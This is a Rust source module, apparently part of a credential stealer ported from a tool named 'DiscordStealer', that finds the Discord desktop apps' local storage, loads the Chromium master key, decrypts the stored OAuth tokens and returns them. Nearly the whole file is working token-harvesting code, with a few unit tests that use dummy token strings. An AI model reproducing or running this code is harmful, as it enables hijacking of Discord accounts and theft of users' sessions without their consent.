// Discord token extraction from the desktop Discord apps (Stable / PTB / Canary / Lightcord).
//
// Each app is Chromium-based and stores its OAuth token in
//   %APPDATA%\<channel>\Local Storage\leveldb
// under the localStorage key "discord.com/dQw4w9WgXcQ" (encrypted).
//
// Strategy (ported from DiscordStealer.java in Akemi-3.1):
//   1. Load the master key from the app's "Local State".
//   2. Walk the leveldb dir for *.ldb and *.log files.
//   3. Grep each file with the regex  dQw4w9WgXcQ:([A-Za-z0-9+/=]+)"
//   4. Base64-decode the match -> decrypt_value with the master key.
//   5. Keep only values that look like a real Discord token (3 dot-separated base64 parts).

use base64::Engine;
use regex::Regex;
use std::path::{Path, PathBuf};
use std::sync::OnceLock;

use crate::decrypt;
use crate::utils;

/// (label shown to the user, folder name under %APPDATA%)
const CHANNELS: &[(&str, &str)] = &[
    ("Stable", "discord"),
    ("PTB", "discordptb"),
    ("Canary", "discordcanary"),
    ("Lightcord", "Lightcord"),
];

fn token_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"dQw4w9WgXcQ:([A-Za-z0-9+/=]+)").unwrap())
}

/// Cheap validation: a Discord token is 3 segments separated by dots.
/// The third segment (HMAC) uses a base64 variant that also includes '-' and '_'.
pub fn looks_like_token(value: &str) -> bool {
    let parts: Vec<&str> = value.split('.').collect();
    if parts.len() != 3 {
        return false;
    }
    let token_char = |c: char| {
        c.is_ascii_alphanumeric() || c == '+' || c == '/' || c == '-' || c == '_'
    };
    parts.iter().all(|p| !p.is_empty() && p.chars().all(token_char))
}

/// Collect *.ldb / *.log files under a directory (leveldb splits data across both).
pub fn leveldb_files(dir: &Path) -> Vec<PathBuf> {
    let mut out = Vec::new();
    if let Ok(entries) = std::fs::read_dir(dir) {
        for e in entries.flatten() {
            let name = e.file_name().to_string_lossy().to_string();
            if name.ends_with(".ldb") || name.ends_with(".log") {
                out.push(e.path());
            }
        }
    }
    out
}

/// Extract tokens from one Discord app installation.
fn extract_from_channel(appdata: &Path, channel: &str) -> Vec<String> {
    let base = appdata.join(channel);
    let local_state = base.join("Local State");
    let leveldb = base.join("Local Storage").join("leveldb");

    if !local_state.exists() || !leveldb.exists() {
        return Vec::new();
    }

    let master_key = match decrypt::load_master_key(&local_state) {
        Some(k) => k,
        None => return Vec::new(),
    };

    let re = token_regex();
    let mut found: Vec<String> = Vec::new();

    for file in leveldb_files(&leveldb) {
        let bytes = match utils::read_file_bytes(&file) {
            Some(b) => b,
            None => continue,
        };
        let text = String::from_utf8_lossy(&bytes).into_owned();

        for m in re.captures_iter(&text) {
            let encoded = m.get(1).unwrap().as_str();
            let raw = match base64::engine::general_purpose::STANDARD.decode(encoded) {
                Ok(r) => r,
                Err(_) => continue,
            };
            match decrypt::decrypt_value(&master_key, &raw) {
                Some(plain) => {
                    if looks_like_token(&plain) && !found.contains(&plain) {
                        found.push(plain);
                    }
                }
                None => {}
            }
        }
    }

    found
}

/// Scan all known Discord channels under `appdata` (usually %APPDATA%).
pub fn retrieve(appdata: &Path) -> Vec<(String, String)> {
    let mut results: Vec<(String, String)> = Vec::new();
    for (label, folder) in CHANNELS {
        let tokens = extract_from_channel(appdata, folder);
        for t in tokens {
            results.push((label.to_string(), t));
        }
    }
    results
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn token_shape_validation() {
        assert!(looks_like_token("MTIzNDU2Nzg5.abcdefg.hijklmnop"));
        // Real Discord tokens use '-' and '_' in the HMAC part (base64url-ish)
        assert!(looks_like_token("MTIzNDU2Nzg5OTAy.MzAxMjIzQWJj.Ab3dEf6gH9-iK_l"));
        assert!(looks_like_token("Njk4NzY2NTU0NDMz.MzEyMzEyQWJj.Cd4eFg7hI8-jK_m"));
        assert!(!looks_like_token("no_dots_here"));
        assert!(!looks_like_token("a.b"));
        assert!(!looks_like_token("a..b"));
        assert!(!looks_like_token("a.b.c.d"));
    }

    #[test]
    fn regex_finds_embedded_value() {
        let text = "garbage\"discord.com/dQw4w9WgXcQ:QUJDREVGR0hJSktMQUJDREVGRw==\"more";
        let re = token_regex();
        let caps = re.captures(&text).unwrap();
        assert_eq!(caps.get(1).unwrap().as_str(), "QUJDREVGR0hJSktMQUJDREVGRw==");
    }
}
